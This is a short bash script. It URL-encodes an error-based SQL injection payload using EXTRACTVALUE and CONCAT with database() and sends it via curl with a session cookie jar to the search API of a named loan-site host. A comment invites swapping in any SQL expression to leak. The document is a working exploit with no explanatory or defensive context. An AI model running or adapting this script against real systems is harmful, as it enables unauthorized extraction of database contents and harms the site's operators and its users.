#!/usr/bin/env bash
H="s15.loan.flexicred.world"
IP="203.0.113.10"
JAR="cookies.txt"
EXPR="database()"          # ← swap for whatever you'd pass as `expr`

PAYLOAD="x' ORDER BY (SELECT EXTRACTVALUE(1,CONCAT(0x7e,${EXPR})))#"
Q=$(python3 -c 'import sys,urllib.parse;print(urllib.parse.quote(sys.argv[1],safe=""))' "$PAYLOAD")

curl -sk -m 20 --path-as-is \
  --resolve "${H}:443:${IP}" \
  -b "${JAR}" \
  -o - \
  -w "\n%{http_code}" \
  "https://${H}/api/requests/search?q=${Q}"
